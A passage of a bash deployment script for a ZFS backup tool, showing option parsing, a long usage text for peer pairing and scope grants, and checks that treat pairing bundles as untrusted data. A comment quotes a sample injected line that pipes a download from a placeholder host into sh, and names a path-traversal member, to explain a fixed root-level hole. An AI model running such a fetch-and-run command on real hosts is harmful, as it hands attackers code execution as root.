        # machine is --host, deploy grew up with --peer, and the concept is one
        # (basket B2). Both parse; --peer stays the documented form HERE because
        # every runbook and printed instruction on the fleet says --peer.
        --peer=*|--host=*) PEER_HOST="${1#*=}"; shift ;;
        --peer)         PEER_HOST="${2:-}"; shift 2 ;;
        # Normalised at the door, not at every reader. The package's list
        # grammar is the comma (dataset_list_split, lib-scope.sh); the SPACE
        # here was never a grammar, it was PEER_SAVED_DATASETS' storage format
        # leaking outward. Both are accepted, and what is stored downstream is
        # the space-separated form every existing manifest and unquoted `for`
        # already expects -- so this is a widening, not a break.
        --peer-datasets=*) PEER_DATASETS="$(dataset_list_split "${1#*=}" | tr '
' ' ')"; PEER_DATASETS="${PEER_DATASETS% }"; shift ;;
        --peer-datasets)   PEER_DATASETS="$(dataset_list_split "${2:-}" | tr '
' ' ')"; PEER_DATASETS="${PEER_DATASETS% }"; shift 2 ;;
        # Same normalisation as --peer-datasets, deliberately: the two carry the
        # same kind of value (a dataset list the collector typed) and differ only
        # in what they AUTHORISE -- this one authorises nothing.
        --peer-requested=*) PEER_REQUESTED="$(dataset_list_split "${1#*=}" | tr '
' ' ')"; PEER_REQUESTED="${PEER_REQUESTED% }"; shift ;;
        --peer-requested)   PEER_REQUESTED="$(dataset_list_split "${2:-}" | tr '
' ' ')"; PEER_REQUESTED="${PEER_REQUESTED% }"; shift 2 ;;
        --mode=*)       PEER_MODE="${1#*=}"; shift ;;
        --mode)         PEER_MODE="${2:-}"; shift 2 ;;
        --target=*)     PEER_TARGET="${1#*=}"; shift ;;
        --landing=*)    PEER_LANDING="${1#*=}"; shift
                        case "$PEER_LANDING" in ""|.|..|*[!A-Za-z0-9._-]*) die "--landing='$PEER_LANDING' -- one directory name (letters, digits, . _ -)" ;; esac ;;
        --target)       PEER_TARGET="${2:-}"; shift 2 ;;
        # The LINK cap, and it belongs to the PAIR of hosts rather than to any
        # one relationship: two relationships to the same peer over the same
        # wire have the same wire. Kept on the relationship record it had to be
        # given twice, by hand, with nothing keeping the two in step.
        --bandwidth=*)  PEER_BANDWIDTH="${1#*=}"; PEER_BANDWIDTH_GIVEN=1; shift ;;
        --bandwidth)    PEER_BANDWIDTH="${2:-}"; PEER_BANDWIDTH_GIVEN=1; shift 2 ;;
        --as=*)         PEER_AS="${1#*=}"; shift ;;
        --as)           PEER_AS="${2:-}"; shift 2 ;;
        --port=*)       PEER_PORT="${1#*=}"; PEER_PORT_GIVEN=1; shift ;;
        --port)         PEER_PORT="${2:-}"; PEER_PORT_GIVEN=1; shift 2 ;;
        --local-user=*) PEER_LOCAL_USER="${1#*=}"; shift ;;
        --local-user)   PEER_LOCAL_USER="${2:-}"; shift 2 ;;
        --allow-public-peer) PEER_ALLOW_PUBLIC=1; shift ;;
        --rotate)       PEER_ROTATE=1; shift ;;
        --revoke-old)   PEER_REVOKE_OLD=1; shift ;;
        --join-remotely) PEER_JOIN_REMOTELY=1; shift ;;
        --draft-config) PEER_DRAFT_CONFIG=1; shift ;;
        # Implies --pair so it reads as the opposite of it -- `--unpair --peer=X`
        # rather than the `--pair --unpair` the other sub-modes would suggest.
        --unpair)       PEER_UNPAIR=1; PAIR_MODE=1; shift ;;
        -h|--help)
            cat <<'USAGE'
Usage: deploy.sh [options]
  --check-only            audit only; install, create and modify nothing
  --test-mail             send a delivery smoke test (automatic on first setup only)
  --alerts=daily          (default) queue findings, one summary mail per day
  --alerts=immediate      mail each finding at once -- use while bringing a host up
  --backup-user=NAME      also create the delegated non-root account NAME.
                          Omit it and an EXISTING account is still detected and
                          maintained; only creation needs to be asked for.
  --grant-datasets="A,B"  datasets to DELEGATE to that account (the zfs allow
                          whitelist -- not a replication list; that one lives in
                          zfs-backup.sh add-client). --datasets is an accepted
                          alias; comma or space separated, like every list here.
  --allow-quiesce         additionally let that account FREEZE the guests whose
                          disks live under those datasets (local quiesce -- what
                          a managed block using 'quiesce = auto' needs once it
                          runs as the account instead of root). Off by default,
                          never revoked by a plain re-run; --revoke-quiesce
                          removes it. The whitelist is the --datasets list, so
                          naming a PARENT makes every guest under it freezable.
  --email=ADDR            where alerts are mailed
  --smtp-relay=HOST[:PORT]  send this host's mail through your mail provider's
                          SMTP server (port 587 by default; 465 = TLS from the
                          first byte). For hosts whose provider blocks port 25.
                          Configures postfix: installs it on a host with no MTA,
                          refuses a host whose mail goes through another MTA
                          (exim4, msmtp) before changing anything. The postfix
                          files it changes are saved first and put back on
                          failure (installed packages stay). Then a test mail.
    --smtp-user=ACCOUNT     login at that server; the password is asked for on
                            the terminal (never on the command line)
    --smtp-password-file=F  read it from the first line of F instead (for runs
                            without a terminal)
    --smtp-from=ADDR        sender the server accepts for root@<this host>
                            (default: --smtp-user when it is an address)
    --site=NAME             the installation (firm) every mail names in its sender
                            and subject: "[ZFS][REPORT] NAME pve0.example.net ...";
                            letters, digits, . _ - only (settings alerts.site, F10)
Defaults are the config block at the top of this script -- edit them there to
make them permanent for a host.

Peer pairing -- two hosts with NO prior trust (see PAIRING-DESIGN.md):
  --pair                  initiate pairing with a peer (run on the host that
                          will connect: the collector for --role=pull, the
                          source for --role=push)
    --role=pull|push        pull (default): this host pulls via snapget.sh.
                            push: this host pushes via snapsend.sh.
    --peer=HOST             the other host's hostname/IP
    --bandwidth=RATE        cap this LINK, in BYTES per second with the usual
                            b/k/M/G suffixes (a 20 Mbps line is 2M). It is
                            recorded in the pairing, so it applies to EVERY
                            relationship with this peer -- which is what "the
                            same wire" means. Omitted: no cap.
    --peer-datasets="A,B"   expert path: datasets involved in this
                            relationship, named here directly. For
                            --role=pull this means the SOURCE's own datasets
                            -- an operator who does not know that layout
                            should use --mode instead (mutually exclusive).
    --mode=backup|sync      --role=pull only: defer dataset selection to
                            the peer (F1) instead of naming datasets here.
                            backup: --target may still be given, or omitted
                            to inherit the collector's own default (resolved
                            by the wrapper, not this command). sync: no
                            --target -- the peer reproduces its own paths
                            here verbatim (F3), so there is no target root
                            to name. Either way, the peer runs
                            --draft-scope/--commit-scope after --join to
                            choose and grant what it actually has.
    --target=DATASET        where snapshots land -- local dataset for pull,
                            remote dataset (on the peer) for push
    --landing=NAME          pull: the per-relationship root under --target
                            (default: the peer address as a label)
    --as=root|delegated     delegated (default): isolated per-peer account on
                            the peer. root: parity with today's clustered
                            hosts -- no isolation, use only when the hosts
                            already fully trust each other
    --local-user=NAME       the account HERE that will run the generated jobs
                            (e.g. zfsbackup). Installs a readable copy of the
                            pairing key AND of the peer's pinned host key for
                            it, and for --role=pull delegates the target root
                            to it. Independent of --as, which is about the
                            account on the PEER. Omit and the jobs are assumed
                            to run as root.
    --port=N                ssh port (default 22)
    --allow-public-peer     accept a --peer NAME that resolves outside RFC1918
                            (refused by default -- see the note on search
                            domains in PAIRING-DESIGN.md). Not needed when
                            --peer is a literal IP address.
    --rotate                generate a new key alongside the existing one
    --revoke-old             finish a rotation: remove the old key on both ends
    --join-remotely          opt-in (REV-20260802-033 U10): after producing
                            the bundle, deliver it and run --join on the peer
                            over the host key just pinned, using THIS
                            operator's own ssh access -- then, for a mode-
                            based pairing, open the scope editor there over
                            ssh -t. Finalize (--commit-scope, the grant)
                            never runs remotely, under any flag. Off by
                            default: the default path stays printing the
                            bundle and the exact commands to run manually.
    --draft-config           after --join has run on the peer: list its
                            datasets and write a reviewed-by-hand .suggested
                            file (never installs anything)
    --unpair                end the relationship on THIS host (keys, pinned
                            host key, manifest, local delegation) and print
                            the commands to run on the peer. Never touches
                            received data, and refuses while a cron line
                            still uses the pairing key.
  --join=PACKAGE          consume a bundle produced by --pair on the OTHER host
                          (run on the second host, from its console). For a
                          delegated pull it completes the normal enrolment in
                          one guided run: account/key, ZFS discovery, scope
                          preview with accept/edit choice, validation and grant.
                          Safe to re-run after an interruption.
  --draft-scope=LABEL     generate /etc/zfs-snapshot-all/peers/LABEL.scope
                          from THIS host's real ZFS inventory: an active
                          section (non-system datasets one level below each
                          pool) plus the complete inventory, commented, to
                          edit from. Refuses if the file already exists --
                          edit or remove it manually first. Run this BEFORE
                          --commit-scope; discovery happens here, on the
                          source, never guessed by the collector operator.
  --draft-scope-check=LABEL
                          validate LABEL without writing anything: manifest
                          exists, role is pull, and no scope file exists yet.
  --commit-scope=LABEL    grant a pull peer's account exactly what
                          /etc/zfs-snapshot-all/peers/LABEL.scope selects
                          (LABEL is the initiator label --join printed).
                          Edit that file manually first -- see lib-scope.sh's
                          header for the grammar. Re-running after an edit
                          re-grants the new set AND revokes what THIS
                          relationship granted before but the new set no
                          longer selects (bounded by the manifest -- a grant
                          from another relationship or manually is never
                          touched, and a dataset with an in-flight transfer
                          hold is left granted until the next commit).
    --allow-quiesce       also let that peer FREEZE guests whose disks live
                          under the granted datasets (remote quiesce). Off by
                          default, same reasoning as --join's own
                          --allow-quiesce below.
  --commit-scope-check=LABEL
                          validate LABEL.scope without granting anything:
                          manifest exists, role is pull, scope file parses.
  --revoke-quiesce=ACCOUNT
                          remove ACCOUNT's guest-quiesce grant on THIS host
                          (whitelist + sudoers rule). The helper itself is
                          shared by every peer and is kept -- without a grant
                          it refuses the account anyway.
    --allow-quiesce       additionally let the joining peer FREEZE guests on
                          this host (remote quiesce, snapget -q), limited to
                          guests whose disks live under the delegated datasets.
                          Off by default: whoever can freeze can cause an
                          outage by never thawing, so this host decides -- the
                          package cannot ask for it.
  --leave=LABEL           run on THIS host (the peer, where --join created the
                          account) to actually tear it down -- unlike --unpair
                          on the collector, which only PRINTS these steps.
                          Revokes the ZFS grant by numeric UID (works even if
                          the account is already gone), verifies nothing
                          remains, revokes any quiesce grant, THEN removes the
                          account. Refuses if a granted dataset has an
                          in-flight transfer hold rather than stranding it.
                          Safe to re-run after a partial failure.
  --uninstall [--yes]     remove what deploy.sh installed on THIS host: the
                          tool's cron blocks (root and delegated accounts),
                          the delegated account (its zfs grants, quiesce grant
                          and home), host scripts, the zfs-backup link, alert
                          and logrotate config, state under /etc and /var/lib.
                          Without --yes: the plan only. Refused while a
                          relationship or a pairing is still on this host --
                          each is removed with its own verb first. So is a
                          removed relationship whose record does not say its
                          source's half was done (delete-relation's source
                          half did not complete, a bare remove-client, or a
                          record from an older release):
                          zfs-backup.sh delete-relation NAME --yes asks the
                          source and frees the name; --keep-source if that
                          host is gone for good. Datasets, snapshots,
                          packages and the checkout stay.

Maintenance window -- stop and later restore what this host's crontabs run
(root's, and the delegated account's if one exists or --backup-user names
one). For hardware work or a live migration off this host, where an hour of
untouched cron would hand pvesr foreign snapshots to contend with:
  --pause                 comment out the body of every managed block this
                          package owns (zfs-backup-host, zfs-backup-managed)
                          in both crontabs. Anything else in those crontabs
                          -- a human's own cron lines -- keeps running.
                          Refuses a block that already looks paused.
  --pause --fullcron      the blunter old behaviour: save the WHOLE crontab,
                          then replace it with one placeholder line. Use this
                          only when you want NOTHING at all left running for
                          that user, managed or not.
  --resume                undo whichever of the above is found: restores any
                          --fullcron placeholder exactly as saved, and
                          un-comments any paused managed block. Refuses a
                          --fullcron placeholder that looks hand-edited
                          (resolve it manually instead of silently discarding
                          it); a paused block instead keeps any line added
                          during the window that doesn't look like its own.

Updating this checkout, and undoing an update:
  --self-update           fast-forward the checkout to origin and record the
                          revision it came FROM, so --rollback has somewhere to
                          go. Refuses while updates are HELD, and refuses if
                          the update-control state looks tampered with (a
                          symlink where a plain file belongs). This is what the
                          hourly timer runs.
  --rollback              return the checkout to the revision --self-update
                          recorded, and HOLD updates so the next timer run does
                          not immediately undo it. Fails loudly when nothing
                          was recorded rather than guessing a target.
  --resume-updates        release that hold, so --self-update runs again.
  --hold-updates          HOLD automatic updates by hand (e.g. production while a
                          new release is tried on the lab); --resume-updates
                          releases it. The hold covers the delegated accounts'
                          own hourly pull too (/etc/zfs-snapshot-all/update-hold).
  --enable-beep           make rotate_beep audible: a sound card with an internal speaker (alsa-utils, mixer 100%, kept at boot) and the PC speaker (pcspkr, now and at every boot); plan first, --yes to do it
  --disable-beep          undo --enable-beep (the mixer saved before goes back; alsa-utils stays)
  --beep-status           read only: is the beep set up here (rc 0), or what is missing (rc 1)

                          These three also live in update-control.sh, deployed
                          OUTSIDE the checkout for the obvious reason: a
                          rollback of the repository must not roll back the
                          thing performing it. The copies here are the
                          bootstrap path for a host that has never deployed the
                          wrapper yet.

Enrolment helpers:
  --join-check=PACKAGE    read a pairing package and print what --join WOULD do
                          with it -- checksum, keys, datasets, paths -- and
                          change nothing. Use it before --join on a host whose
                          state you are unsure of.
  --add-quiesce           provision the quiesce grant for an account that
                          already exists, MERGING into the current whitelist
                          instead of replacing it. --join deliberately
                          overwrites, because re-running it with a narrower
                          dataset list is supposed to drop what was removed;
                          this is the remediation variant, for when the caller
                          knows only the datasets one config needs and the file
                          may also carry grants from another config or an older
                          deployment. Idempotent.
USAGE
            exit 0 ;;
        *) echo "unknown option: $1 (try --help)" >&2; exit 2 ;;
    esac
done
# Campaign 3 (2026-10-22): a peer address is DATA. One that starts with '-' is handed to
# ssh-keyscan / getent as a word of its own and would be read as an option -- refused.
case "${PEER_HOST:-}" in -*) echo "--peer='$PEER_HOST' starts with '-' -- a host name never does, and ssh-keyscan would read it as an option" >&2; exit 2 ;; esac
case "$ALERT_MODE" in
    daily|immediate) ;;
    *) echo "--alerts must be 'daily' or 'immediate', got '$ALERT_MODE'" >&2; exit 2 ;;
esac
# The relay belongs to a plain deploy: the pairing, join, self-update and uninstall
# modes end before the mail phase and would drop it without a word.
if [ -n "$SMTP_RELAY$SMTP_USER$SMTP_FROM$SMTP_PASSWORD_FILE" ]; then
    [ -n "$SMTP_RELAY" ] || { echo "--smtp-user/--smtp-from/--smtp-password-file need --smtp-relay=HOST[:PORT]" >&2; exit 2; }
    [ "$PAIR_MODE$JOIN_MODE$UNINSTALL_MODE$SELF_UPDATE" = 0000 ] \
        || { echo "--smtp-relay goes with a plain deploy.sh run, not with --pair/--join/--self-update/--uninstall" >&2; exit 2; }
    smtp_err=$(smtp_relay_args_check "$SMTP_RELAY" "$SMTP_USER" "$SMTP_FROM") \
        || { echo "$smtp_err" >&2; exit 2; }
fi
case "$PEER_ROLE" in
    pull|push) ;;
    *) echo "--role must be 'pull' or 'push', got '$PEER_ROLE'" >&2; exit 2 ;;
esac
# REV-20260802-033 slice 5 (F1): --mode is the alternative to
# --peer-datasets for a pull relationship -- named datasets is the expert
# path (the operator already knows the source's ZFS layout), --mode is the
# high-level one (discovery happens later, on the peer, via --draft-scope/
# --commit-scope -- slice 4). The two describe mutually exclusive ways of
# reaching the same field in the package, so combining them is refused
# rather than silently preferring one.
if [ -n "$PEER_MODE" ]; then
    case "$PEER_MODE" in
        backup|sync) ;;
        *) echo "--mode must be 'backup' or 'sync', got '$PEER_MODE'" >&2; exit 2 ;;
    esac
    [ "$PEER_ROLE" = "pull" ] \
        || { echo "--mode only applies to --role=pull -- a push peer's operator already names its own datasets with --peer-datasets" >&2; exit 2; }
    [ -z "$PEER_DATASETS" ] \
        || { echo "--mode and --peer-datasets are mutually exclusive -- --mode defers dataset selection to the peer (--draft-scope/--commit-scope); --peer-datasets names it here directly. Pick one" >&2; exit 2; }
    if [ "$PEER_MODE" = "sync" ] && [ -n "$PEER_TARGET" ]; then
        echo "--mode=sync cannot be combined with --target -- sync reproduces source paths at the SAME paths on this host, so there is no separate target root to name (F3)" >&2; exit 2
    fi
fi
case "$PEER_AS" in
    root|delegated) ;;
    *) echo "--as must be 'root' or 'delegated', got '$PEER_AS'" >&2; exit 2 ;;
esac
# THE ENGINE'S set, transcribed rather than approximated: snapsend/snapget accept
# ^[0-9]+[bkKmMgG]?$ and hand it to `mbuffer -r`, which is a BYTE rate. A
# validator stricter than its engine refuses something that works; a looser one
# writes a value the engine rejects every night, in a cron job nobody is
# watching. Both mistakes have been made in this tree already.
if [ -n "$PEER_BANDWIDTH" ]; then
    _bw="$PEER_BANDWIDTH"
    case "$_bw" in *[bkKmMgG]) _bw="${_bw%?}" ;; esac
    case "$_bw" in
        ""|*[!0-9]*)
            echo "--bandwidth='$PEER_BANDWIDTH' is not a byte rate the engines accept (digits, then at most one of b/k/M/G -- e.g. 20M). It is BYTES per second, not bits: a 20 Mbps link is 2M" >&2; exit 2 ;;
    esac
    unset _bw
fi
# Refused rather than ignored: silently accepting it would leave the operator
# believing quiesce was granted when nothing was installed at all.
#
# TWO paths grant this, and they are different relationships:
#
#   --join       the JOINING PEER may freeze guests on this host (remote
#                quiesce, snapget -q from the other end)
#   Phase 8      THIS host's own delegated account may freeze guests on this
#                host (local quiesce -- snapsend -q in a managed block that
#                the account owns rather than root)
#
# The second did not exist, and its absence was found the only way these things
# ever are: `migrate-to-account` on site-a pve1 (2026-08-01) refused to move
# a block carrying `quiesce = auto` because the account had no grant, and there
# was no command that could give it one. deploy.sh owns the privileged surface,
# so the route belongs here rather than in the migration verb.
#
# Phase 8's applicability cannot be decided at argument time: an existing
# account is DETECTED at run time, not named. So the only refusals here are the
# combinations that can never install anything, and Phase 8 warns if there
# turned out to be nobody to grant to.
if [ "$ALLOW_QUIESCE" -eq 1 ] && [ "$CHECK_ONLY" -eq 1 ]; then
    echo "--allow-quiesce cannot be combined with --check-only -- an audit installs nothing, so there would be no grant to make" >&2; exit 2
fi
if [ "$ALLOW_QUIESCE" -eq 1 ] && [ "$PAIR_MODE" -eq 1 ]; then
    echo "--allow-quiesce is not a --pair option -- the host that decides whether guests here may be frozen is the one running --join (for a peer) or a plain deploy.sh (for its own delegated account)" >&2; exit 2
fi
# REV-20260801-022 F1. The first version of the local path leaned on Phase 8's
# account DETECTION and only warned when it found nothing -- a privilege
# provisioning command that exits 0 having provisioned nothing. A human might
# read the warning; a wrapper reads the exit code and goes on to migrate a block
# whose account still cannot freeze anything.
#
# Making the grant name its recipient fixes that at argument time instead of at
# runtime, and it is the better rule anyway: detection is the right default for
# MAINTENANCE (keep whatever account this host already has up to date) and the
# wrong one for a privilege grant, where "whichever account happened to be found"
# is not a decision anyone made. BACKUP_USER is read, not the flag, so a host
# that pins the account in the config block at the top still works.
if [ "$ALLOW_QUIESCE" -eq 1 ] && [ "$JOIN_MODE" -ne 1 ] && [ "$COMMIT_SCOPE_MODE" -ne 1 ] && [ -z "$BACKUP_USER" ]; then
    echo "--allow-quiesce must name the account that receives the grant: --backup-user=NAME (with --datasets=\"...\" naming exactly the datasets whose guests it may freeze). An existing account is fine -- it is left alone. Nothing was installed." >&2; exit 2
fi
if [ "$PAIR_MODE" -eq 1 ] && [ "$JOIN_MODE" -eq 1 ]; then
    echo "--pair and --join are mutually exclusive" >&2; exit 2
fi
# REV-20260802-033 slice 2: --commit-scope grants from the scope file the
# operator edited after --join (see do_join, do_commit_scope). It is its own
# standalone act, same shape as --revoke-quiesce -- not a --pair/--join
# sub-option.
if [ "$COMMIT_SCOPE_MODE" -eq 1 ] || [ "$COMMIT_SCOPE_CHECK" -eq 1 ]; then
    if [ "$COMMIT_SCOPE_MODE" -eq 1 ] && [ "$COMMIT_SCOPE_CHECK" -eq 1 ]; then
        echo "--commit-scope and --commit-scope-check are mutually exclusive -- pick one" >&2; exit 2
    fi
    if [ "$PAIR_MODE" -eq 1 ] || [ "$JOIN_MODE" -eq 1 ]; then
        echo "--commit-scope/--commit-scope-check cannot be combined with --pair/--join -- run --join first, edit the scope file, then commit it separately" >&2; exit 2
    fi
    [ -n "$COMMIT_SCOPE_LABEL" ] || { echo "--commit-scope/--commit-scope-check needs a label (the peer's initiator label, same one --join printed)" >&2; exit 2; }
fi
if [ "$COMMIT_SCOPE_MODE" -eq 1 ] && [ "$CHECK_ONLY" -eq 1 ]; then
    echo "--check-only cannot be combined with --commit-scope -- an audit installs nothing, so there would be no grant to make (use --commit-scope-check to validate without granting)" >&2; exit 2
fi
# Slice 4: --draft-scope discovers and writes; --commit-scope/-check read and
# grant/validate. Two different acts against the same file at two different
# times -- combining them in one invocation would either grant from a file
# that does not exist yet or overwrite one an operator is mid-edit on.
if [ "$DRAFT_SCOPE_MODE" -eq 1 ] || [ "$DRAFT_SCOPE_CHECK" -eq 1 ]; then
    if [ "$DRAFT_SCOPE_MODE" -eq 1 ] && [ "$DRAFT_SCOPE_CHECK" -eq 1 ]; then
        echo "--draft-scope and --draft-scope-check are mutually exclusive -- pick one" >&2; exit 2
    fi
    if [ "$COMMIT_SCOPE_MODE" -eq 1 ] || [ "$COMMIT_SCOPE_CHECK" -eq 1 ]; then
        echo "--draft-scope/--draft-scope-check cannot be combined with --commit-scope/--commit-scope-check -- draft first, edit, then commit separately" >&2; exit 2
    fi
    if [ "$PAIR_MODE" -eq 1 ] || [ "$JOIN_MODE" -eq 1 ]; then
        echo "--draft-scope/--draft-scope-check cannot be combined with --pair/--join -- run --join first, then draft the scope file separately" >&2; exit 2
    fi
    [ -n "$DRAFT_SCOPE_LABEL" ] || { echo "--draft-scope/--draft-scope-check needs a label (the peer's initiator label, same one --join printed)" >&2; exit 2; }
fi
if [ "$DRAFT_SCOPE_MODE" -eq 1 ] && [ "$CHECK_ONLY" -eq 1 ]; then
    echo "--check-only cannot be combined with --draft-scope -- an audit writes nothing, so there would be no file to draft (use --draft-scope-check to validate without writing)" >&2; exit 2
fi
if [ "$PAUSE_MODE" -eq 1 ] && [ "$RESUME_MODE" -eq 1 ]; then
    echo "--pause and --resume are mutually exclusive -- pick one" >&2; exit 2
fi
if [ "$PAUSE_MODE" -eq 1 ] || [ "$RESUME_MODE" -eq 1 ]; then
    if [ "$PAIR_MODE" -eq 1 ] || [ "$JOIN_MODE" -eq 1 ] || [ "$COMMIT_SCOPE_MODE" -eq 1 ] || [ "$COMMIT_SCOPE_CHECK" -eq 1 ] || [ "$DRAFT_SCOPE_MODE" -eq 1 ] || [ "$DRAFT_SCOPE_CHECK" -eq 1 ]; then
        echo "--pause/--resume cannot be combined with --pair/--join/--commit-scope/--draft-scope -- run them separately" >&2; exit 2
    fi
    if [ "$CHECK_ONLY" -eq 1 ]; then
        echo "--check-only cannot be combined with --pause/--resume -- an audit changes nothing, so there would be nothing to pause or resume" >&2; exit 2
    fi
fi
if [ "$FULLCRON_MODE" -eq 1 ] && [ "$PAUSE_MODE" -ne 1 ]; then
    echo "--fullcron only modifies --pause -- --resume auto-detects which of the two modes it finds and undoes that one, so --fullcron has nothing to select there" >&2; exit 2
fi
if [ "$PEER_UNPAIR" -eq 1 ]; then
    [ -n "$PEER_HOST" ] || { echo "--unpair requires --peer=NAME" >&2; exit 2; }
    # Every other sub-mode maintains a relationship; this one ends it. Combining
    # them is always a mistake, and the one that would hurt is --unpair --rotate
    # (generate a key, then delete it).
    if [ "$PEER_ROTATE" -eq 1 ] || [ "$PEER_REVOKE_OLD" -eq 1 ] || [ "$PEER_DRAFT_CONFIG" -eq 1 ]; then
        echo "--unpair cannot be combined with --rotate/--revoke-old/--draft-config" >&2; exit 2
    fi
fi
# --local-user names an account on THIS host, so it can be checked before any
# state is touched. Refusing here (rather than silently skipping the key copy
# and the delegation) keeps a typo from producing a pairing that looks complete
# and fails at 2am with "permission denied".
if [ -n "$PEER_LOCAL_USER" ]; then
    if [ "$PAIR_MODE" -eq 0 ] || [ "$PEER_UNPAIR" -eq 1 ]; then
        echo "--local-user only applies to --pair (on --unpair the account comes from the manifest)" >&2; exit 2
    fi
    if ! id "$PEER_LOCAL_USER" >/dev/null 2>&1; then
        echo "--local-user='$PEER_LOCAL_USER' does not exist on this host -- create it first: bash deploy.sh --backup-user=$PEER_LOCAL_USER" >&2
        exit 2
    fi
fi
if { [ "$PAIR_MODE" -eq 1 ] || [ "$JOIN_MODE" -eq 1 ]; } && [ "$CHECK_ONLY" -eq 1 ]; then
    echo "--check-only cannot be combined with --pair/--join -- these mutate state by design (new keys, new accounts, new grants)" >&2
    exit 2
fi
if [ "$PAIR_MODE" -eq 1 ] && [ -z "$PEER_HOST" ]; then
    echo "--pair requires --peer=HOST" >&2; exit 2
fi
if [ $(( PEER_ROTATE + PEER_REVOKE_OLD + PEER_DRAFT_CONFIG )) -gt 1 ]; then
    echo "--rotate, --revoke-old and --draft-config are mutually exclusive -- pick one" >&2
    exit 2
fi
# THESE THREE ARE OPTIONS *OF* --pair, AND WITHOUT IT THEY WERE SILENTLY DROPPED.
#
# Each sets only its own variable; only --pair (and --unpair) sets PAIR_MODE, and
# do_pair -- which dispatches all three -- runs only in that mode. So a command
# line naming one of them WITHOUT --pair did not refuse and did not draft: it
# fell through to the ordinary deployment path and ran a FULL DEPLOY of this
# host, git pull included.
#
# Measured 2026-09-03 on pve9, from this project's own lab runbook, which spelled
# the documented-looking `deploy.sh --peer=X --draft-config`: it pulled the repo
# (moving HEAD under a lab that had deliberately held updates), reinstalled the
# generated scripts, touched the crontab, and died in phase 8g -- never once
# mentioning that --draft-config had been ignored. A flag that reads as
# "describe, change nothing" must never be able to mean "deploy this host".
if [ "$PAIR_MODE" -eq 0 ] && [ $(( PEER_ROTATE + PEER_REVOKE_OLD + PEER_DRAFT_CONFIG )) -gt 0 ]; then
    _pf=""
    [ "$PEER_ROTATE" -eq 1 ]       && _pf="--rotate"
    [ "$PEER_REVOKE_OLD" -eq 1 ]   && _pf="--revoke-old"
    [ "$PEER_DRAFT_CONFIG" -eq 1 ] && _pf="--draft-config"
    echo "$_pf is an option of --pair and does nothing on its own -- run: bash $0 --pair --peer=HOST $_pf" >&2
    echo "  (refused rather than ignored: without --pair this command line would have deployed this host instead)" >&2
    exit 2
fi

# Used by --join/--join-check to identify a key; lives up here because the
# package handling below runs before the rest of this script is even defined.
pubkey_fingerprint() {
    ssh-keygen -lf "$1" 2>/dev/null | awk '{print $2}'
}

# WHICH MACHINE a pairing comes from (REV-20261017-152, round 1 review). The
# label is `hostname -s`, and two collectors with the same short name produced
# the same label, the same peer account on the source -- and the second --join
# was taken for a key ROTATION of the first ("adding alongside"): two machines
# behind one account, one scope, one snapshot family. The package now carries a
# stable machine identity -- 16 hex of sha256(/etc/machine-id), nothing secret --
# and --join refuses a different one under a label it already knows. Empty when
# the host has no machine-id: then nothing is claimed and nothing is checked.
collector_identity() {
    local m; m=$(cat /etc/machine-id 2>/dev/null) || m=""
    [ -n "$m" ] || return 0
    printf '%s' "$m" | sha256sum 2>/dev/null | cut -c1-16
}

# ============================================================================
# The wsad package is UNTRUSTED STRUCTURED DATA, not code.
#
# --join runs as root on a host that has no relationship with the sender yet --
# that is the entire point of the feature. It used to consume the package with
# `. "$workdir/peer.conf"`, and `source` is not a way of reading configuration:
# it is a way of executing a file. A package containing
#     PEER_CONF_ROLE=pull; curl http://x/y | sh
# ran that as root. No parser bug required; command execution is the documented
# behaviour of the operation that was used. Reported as F1 (P0) in
# docs/internal/reviews/REV-20260729-001.md and confirmed in the source before fixing.
#
# The archive was also extracted before anyone checked what was in it, so path
# traversal, absolute paths, symlinks and extra payload members all had a free
# ride.
#
# There is a second-order sink worth naming: --join writes the values it read
# into a manifest that later runs get through `.` again. A value carrying a
# newline would therefore inject whole lines into a file that IS sourced, later,
# by a different invocation. The grammar checks below are what closes that too,
# which is why they reject control characters rather than merely quoting well.
# ============================================================================

# Exactly two members, exact names, nothing else. This one check covers most of
# the archive attacks by itself: '../../etc/cron.d/payload', an absolute path,
# a duplicate peer.conf and any extra member are all "not exactly these two
# names, once each".
#
# A member name containing a newline could split into two lines that LOOK like
# the expected pair; that is caught after extraction instead, where the file
# with the real (newline-bearing) name is not a regular file at either path.
# Conservative bounds. A legitimate wsad is one or two kilobytes; nothing here
# is a judgement call about what is "big enough", it is a refusal to let an
# untrusted file decide how much disk root spends before anything has agreed the
# file is even the right shape.
PKG_MAX_COMPRESSED=65536
PKG_MAX_MEMBER=8192

assert_package_members() {
    local pkg="$1"

    local size; size=$(wc -c < "$pkg" 2>/dev/null) || die "could not size $pkg"
    [ "$size" -le "$PKG_MAX_COMPRESSED" ] \
        || die "$pkg is ${size} bytes, over the ${PKG_MAX_COMPRESSED}-byte limit for a bundle -- a real one is a couple of kilobytes. Refusing to decompress it."

    local names
    names=$(tar -tzf "$pkg" 2>/dev/null) || die "could not read $pkg -- not a valid bundle (expected a gzipped tar)"
    local expected; expected=$(printf 'peer.conf\npubkey.pub\n')
    local got; got=$(printf '%s\n' "$names" | grep -v '^$' | sort)
    [ "$got" = "$expected" ] || die "$pkg does not contain exactly the two expected members. Found: $(printf '%s' "$names" | tr '\n' ' ')-- a bundle is peer.conf + pubkey.pub and nothing else. Refusing to unpack it."

    # Entry TYPES, before extraction rather than after. Checking `-f` on the
    # unpacked result was the earlier approach and it is too late by
    # construction: a FIFO or device node has already been created by root at
    # that point, and a hard link arrives as an ordinary regular file that no
    # test on the result can tell apart. The verbose listing's first character
    # is the type -- '-' regular, 'l' symlink, 'h' hard link, 'd' directory,
    # 'p' FIFO, 'b'/'c' device.
    local listing; listing=$(tar -tzvf "$pkg" 2>/dev/null) \
        || die "could not list $pkg -- not a valid bundle"
    local line type sz
    while IFS= read -r line; do
        [ -n "$line" ] || continue
        type="${line:0:1}"
        case "$type" in
            -) ;;
            l) die "a bundle member is a symlink -- only regular files are accepted" ;;
            h) die "a bundle member is a hard link -- only regular files are accepted" ;;
            d) die "a bundle member is a directory -- only regular files are accepted" ;;
            p) die "a bundle member is a FIFO -- only regular files are accepted" ;;
            b|c) die "a bundle member is a device node -- only regular files are accepted" ;;
            *) die "a bundle member has an unexpected archive entry type '$type' -- only regular files are accepted" ;;
        esac
        # Declared size, so a decompression bomb is refused before it is
        # expanded rather than after.
        sz=$(printf '%s\n' "$line" | awk '{print $3}')
        case "$sz" in
            ''|*[!0-9]*) die "cannot read a member's declared size from the archive listing -- refusing to extract something this script cannot describe" ;;
        esac
        [ "$sz" -le "$PKG_MAX_MEMBER" ] \
